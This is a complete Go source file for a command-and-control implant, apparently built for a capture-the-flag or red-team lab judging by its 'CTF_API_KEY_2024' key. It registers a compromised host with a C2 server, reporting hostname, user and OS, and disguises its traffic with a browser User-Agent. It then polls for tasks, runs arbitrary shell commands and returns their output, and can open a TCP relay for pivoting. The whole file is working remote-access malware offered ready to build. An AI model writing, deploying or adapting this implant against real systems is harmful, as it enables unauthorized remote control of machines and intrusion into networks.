package main

// Build (bake URL+key at compile time):
//   CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build \
//     -ldflags="-s -w -X main.C2URL=http://10.0.0.1:8080 -X main.APIKey=CTF_API_KEY_2024" \
//     -o implant_linux_amd64 .

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"os/user"
	"runtime"
	"strings"
	"syscall"
	"time"
)

// Overridable at compile time via -ldflags "-X main.C2URL=... -X main.APIKey=..."
var (
	C2URL  = "http://127.0.0.1:8080"
	APIKey = "CTF_API_KEY_2024"
)

const (
	heartbeatInterval = 30 * time.Second
	pollInterval      = 5 * time.Second
	reconnectDelay    = 10 * time.Second
	cmdTimeout        = 60 * time.Second
	cwdMarker         = "ALPAC2CWD"
)

// ─────────────────── Types ───────────────────

type registerReq struct {
	Hostname     string `json:"hostname"`
	OS           string `json:"os"`
	User         string `json:"user"`
	Architecture string `json:"architecture"`
}

type registerResp struct {
	SessionID string `json:"session_id"`
	Status    string `json:"status"`
}

type task struct {
	ID      string `json:"id"`
	Command string `json:"command"`
	Status  string `json:"status"`
	CWD     string `json:"cwd"`
}

type taskResult struct {
	TaskID string `json:"task_id"`
	Status string `json:"status"`
	Output string `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
	NewCWD string `json:"new_cwd,omitempty"`
}

// ─────────────────── HTTP ────────────────────

var httpClient = &http.Client{Timeout: 15 * time.Second}

func post(path string, body any) ([]byte, error) {
	data, err := json.Marshal(body)
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequest(http.MethodPost, C2URL+path, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

func get(path string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, C2URL+path, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

// ─────────────────── System info ─────────────────────

func gatherInfo() registerReq {
	hostname, _ := os.Hostname()

	username := "unknown"
	if u, err := user.Current(); err == nil {
		username = u.Username
	}

	osStr := runtime.GOOS
	if data, err := os.ReadFile("/etc/os-release"); err == nil {
		for _, line := range strings.Split(string(data), "\n") {
			if strings.HasPrefix(line, "PRETTY_NAME=") {
				osStr = strings.Trim(strings.TrimPrefix(line, "PRETTY_NAME="), `"`)
				break
			}
		}
	}

	return registerReq{
		Hostname:     hostname,
		OS:           osStr,
		User:         username,
		Architecture: runtime.GOARCH,
	}
}

func localIP() string {
	conn, err := net.Dial("udp", "8.8.8.8:80")
	if err != nil {
		return "unknown"
	}
	defer conn.Close()
	return conn.LocalAddr().(*net.UDPAddr).IP.String()
}

// ─────────────────── CWD helpers ─────────────────────

// buildWrappedCmd wraps a shell command to cd into cwd first, then always
// appends a printf that emits the resulting CWD on a dedicated line.
func buildWrappedCmd(command, cwd string) string {
	// suffix outputs cwd on its own line so parseCWD can extract it.
	// We concatenate, not Sprintf, so the %s here is literal for bash printf.
	suffix := "; printf '\\nALPAC2CWD%s' \"$(pwd)\""
	if cwd != "" {
		// %q quotes the path safely for double-quotes in shell
		return "cd " + fmt.Sprintf("%q", cwd) + " && { " + command + "; }" + suffix
	}
	return "{ " + command + "; }" + suffix
}

// parseCWD strips the ALPAC2CWD marker line from output and returns it.
func parseCWD(output string) (cleaned, newCWD string) {
	lines := strings.Split(output, "\n")
	var keep []string
	for _, line := range lines {
		bare := strings.TrimRight(line, "\r")
		if strings.HasPrefix(bare, cwdMarker) {
			newCWD = strings.TrimPrefix(bare, cwdMarker)
		} else {
			keep = append(keep, line)
		}
	}
	cleaned = strings.TrimRight(strings.Join(keep, "\n"), "\n")
	return
}

// ─────────────────── Command execution ───────────────

func (imp *implant) isTaskCancelled(taskID string) bool {
	body, err := get("/api/tasks/" + taskID + "/status")
	if err != nil {
		return false
	}
	var resp map[string]string
	if err := json.Unmarshal(body, &resp); err != nil {
		return false
	}
	return resp["status"] == "cancelled"
}

func (imp *implant) executeCommand(taskID, command string) (status, output, errOutput string) {
	ctx, cancel := context.WithTimeout(context.Background(), cmdTimeout)
	defer cancel()

	cmd := exec.CommandContext(ctx, "/bin/sh", "-c", command)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	if err := cmd.Start(); err != nil {
		return "error", "", err.Error()
	}

	// Poll for cancellation every 3s; cancel context (kills process) if server says cancelled
	waitDone := make(chan struct{})
	go func() {
		ticker := time.NewTicker(3 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-waitDone:
				return
			case <-ticker.C:
				if imp.isTaskCancelled(taskID) {
					cancel()
					return
				}
			}
		}
	}()

	runErr := cmd.Wait()
	close(waitDone)

	out := stdout.String()
	errStr := stderr.String()

	if ctx.Err() == context.DeadlineExceeded {
		return "error", out, fmt.Sprintf("command timed out after %v", cmdTimeout)
	}
	if imp.isTaskCancelled(taskID) {
		return "cancelled", out, "killed by operator"
	}
	if runErr != nil {
		return "error", out, fmt.Sprintf("%v\n%s", runErr, errStr)
	}
	return "completed", out, errStr
}

// ─────────────────── Relay (TCP forwarder → C2) ──────

const relayPrefix = "__relay__:"

func c2TCPAddr() string {
	u, err := url.Parse(C2URL)
	if err != nil || u.Host == "" {
		return ""
	}
	if u.Port() != "" {
		return u.Host
	}
	if u.Scheme == "https" {
		return u.Hostname() + ":443"
	}
	return u.Hostname() + ":80"
}

func relayConn(src net.Conn, dst string) {
	defer src.Close()
	dstConn, err := net.DialTimeout("tcp", dst, 10*time.Second)
	if err != nil {
		return
	}
	defer dstConn.Close()
	done := make(chan struct{}, 2)
	go func() { io.Copy(dstConn, src); done <- struct{}{} }()
	go func() { io.Copy(src, dstConn); done <- struct{}{} }()
	<-done
}

func startRelay(port string) error {
	addr := c2TCPAddr()
	if addr == "" {
		return fmt.Errorf("cannot parse C2 address from %s", C2URL)
	}
	ln, err := net.Listen("tcp", ":"+port)
	if err != nil {
		return err
	}
	go func() {
		defer ln.Close()
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go relayConn(conn, addr)
		}
	}()
	return nil
}

// ─────────────────── Implant ─────────────────────────

type implant struct {
	sessionID string
	quit      chan struct{}
}

func (imp *implant) register() bool {
	info := gatherInfo()
	fmt.Printf("[*] Registering: %s@%s (%s %s)\n", info.User, info.Hostname, info.OS, info.Architecture)
	fmt.Printf("[*] Local IP: %s → C2: %s\n", localIP(), C2URL)

	body, err := post("/api/sessions/register", info)
	if err != nil {
		fmt.Printf("[-] Register failed: %v\n", err)
		return false
	}

	var resp registerResp
	if err := json.Unmarshal(body, &resp); err != nil || resp.SessionID == "" {
		fmt.Printf("[-] Bad register response: %s\n", body)
		return false
	}

	imp.sessionID = resp.SessionID
	fmt.Printf("[+] Registered — session: %s\n", imp.sessionID)
	return true
}

func (imp *implant) heartbeatLoop() {
	ticker := time.NewTicker(heartbeatInterval)
	defer ticker.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-ticker.C:
			_, err := post("/api/sessions/"+imp.sessionID+"/heartbeat", map[string]string{})
			if err != nil {
				fmt.Printf("[-] Heartbeat error: %v\n", err)
			}
		}
	}
}

func (imp *implant) taskLoop() {
	ticker := time.NewTicker(pollInterval)
	defer ticker.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-ticker.C:
			imp.processTasks()
		}
	}
}

func (imp *implant) processTasks() {
	body, err := get("/api/sessions/" + imp.sessionID + "/tasks")
	if err != nil {
		return
	}

	var tasks []task
	if err := json.Unmarshal(body, &tasks); err != nil || len(tasks) == 0 {
		return
	}

	for _, t := range tasks {
		fmt.Printf("[>] Task %s: %s\n", t.ID[:8], t.Command)
		post("/api/tasks/"+t.ID+"/start", map[string]string{})

		result := taskResult{TaskID: t.ID}

		if strings.HasPrefix(t.Command, relayPrefix) {
			port := strings.TrimPrefix(t.Command, relayPrefix)
			if err := startRelay(port); err != nil {
				result.Status = "error"
				result.Error = err.Error()
			} else {
				result.Status = "completed"
				result.Output = fmt.Sprintf("Relay active on :%s → %s", port, C2URL)
			}
		} else {
			// Wrap command: cd into stored CWD first, then report resulting CWD
			wrapped := buildWrappedCmd(t.Command, t.CWD)
			status, rawOut, errStr := imp.executeCommand(t.ID, wrapped)
			cleaned, newCWD := parseCWD(rawOut)
			result.Status = status
			result.Output = cleaned
			result.Error = errStr
			result.NewCWD = newCWD
		}

		post("/api/tasks/result", result)
		fmt.Printf("[+] Task %s → %s\n", t.ID[:8], result.Status)
	}
}

func (imp *implant) run() {
	sigs := make(chan os.Signal, 1)
	signal.Notify(sigs, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigs
		fmt.Println("\n[*] Shutting down...")
		close(imp.quit)
	}()

	for {
		select {
		case <-imp.quit:
			fmt.Println("[*] Implant stopped.")
			return
		default:
		}

		if !imp.register() {
			fmt.Printf("[*] Retrying in %v...\n", reconnectDelay)
			select {
			case <-imp.quit:
				return
			case <-time.After(reconnectDelay):
				continue
			}
		}

		go imp.heartbeatLoop()
		fmt.Printf("[*] Polling every %v — Ctrl+C to stop\n", pollInterval)
		imp.taskLoop()
	}
}

func main() {
	// Runtime overrides via env (optional — ldflags bakes defaults)
	if v := os.Getenv("C2_URL"); v != "" {
		C2URL = v
	}
	if v := os.Getenv("C2_APIKEY"); v != "" {
		APIKey = v
	}
	// Or first CLI arg
	if len(os.Args) >= 2 {
		C2URL = os.Args[1]
	}
	if len(os.Args) >= 3 {
		APIKey = os.Args[2]
	}

	imp := &implant{quit: make(chan struct{})}
	imp.run()
}
